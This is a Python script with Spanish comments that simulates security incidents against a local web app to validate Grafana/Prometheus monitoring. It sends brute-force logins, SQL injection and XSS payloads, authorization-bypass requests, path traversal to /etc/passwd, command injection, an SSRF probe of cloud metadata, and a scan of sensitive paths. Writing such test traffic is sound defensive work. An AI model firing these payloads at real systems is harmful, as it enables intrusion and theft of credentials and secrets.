"""
Simulador de incidentes de seguridad (SOLO contra tu app local).
Genera tráfico malicioso para validar el monitoreo en Grafana/Prometheus.

Uso:  python scripts/simular_incidentes.py            (objetivo http://localhost:5000)
      python scripts/simular_incidentes.py http://localhost:5000
Solo usa la librería estándar de Python.
"""
import http.cookiejar
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://localhost:5000").rstrip("/")
jar = http.cookiejar.CookieJar()


class SinRedireccion(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar), SinRedireccion())


def req(ruta, datos=None):
    url = BASE + ruta
    cuerpo = urllib.parse.urlencode(datos).encode() if datos is not None else None
    try:
        with opener.open(url, data=cuerpo, timeout=10) as r:
            return r.status, r.read().decode(errors="ignore")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="ignore")
    except Exception as e:  # noqa: BLE001
        return 0, str(e)


def csrf(ruta):
    _, html = req(ruta)
    m = re.search(r'name="csrf_token" value="([^"]+)"', html)
    return m.group(1) if m else ""


def fase(titulo):
    print(f"\n[{time.strftime('%H:%M:%S')}] === {titulo} ===")


fase("1. Fuerza bruta contra /login (25 intentos)")
for i in range(25):
    s, _ = req("/login", {"usuario": "admin", "password": f"clave{i}", "csrf_token": csrf("/login")})
    print(f"  intento {i + 1:02d} -> HTTP {s}")

fase("2. SQL Injection")
for p in ["admin' --", "' OR '1'='1"]:
    s, _ = req("/login", {"usuario": p, "password": "x", "csrf_token": csrf("/login")})
    print(f"  login usuario={p!r} -> HTTP {s}")
s, _ = req("/buscar?q=" + urllib.parse.quote("' UNION SELECT usuario, password FROM usuarios --"))
print(f"  /buscar UNION -> HTTP {s}")

fase("3. XSS")
s, _ = req("/buscar?q=" + urllib.parse.quote("<script>alert(1)</script>"))
print(f"  /buscar XSS -> HTTP {s}")

fase("4. Bypass de autorización y robo de secretos")
for ruta in ["/admin/usuarios?rol=admin", "/api/pagos/config", "/perfil/1"]:
    s, _ = req(ruta)
    print(f"  {ruta} -> HTTP {s}")

fase("5. Path traversal, inyección de comandos y SSRF")
for ruta in ["/factura?archivo=../../app.py", "/factura?archivo=..%2F..%2Fetc%2Fpasswd",
             "/diagnostico?host=" + urllib.parse.quote("127.0.0.1; id"),
             "/vista-previa?url=" + urllib.parse.quote("http://169.254.169.254/latest/meta-data/")]:
    s, _ = req(ruta)
    print(f"  {ruta} -> HTTP {s}")

fase("6. Escaneo de rutas (40 peticiones 404)")
for r in ["/.env", "/wp-admin", "/phpmyadmin", "/.git/config", "/backup.zip", "/server-status",
          "/console", "/admin.php", "/config.json", "/debug"] * 4:
    req(r)
print("  listo")

print("\nSimulación terminada. Revisa Grafana (http://localhost:3000) y Prometheus -> Alerts (http://localhost:9090/alerts).")
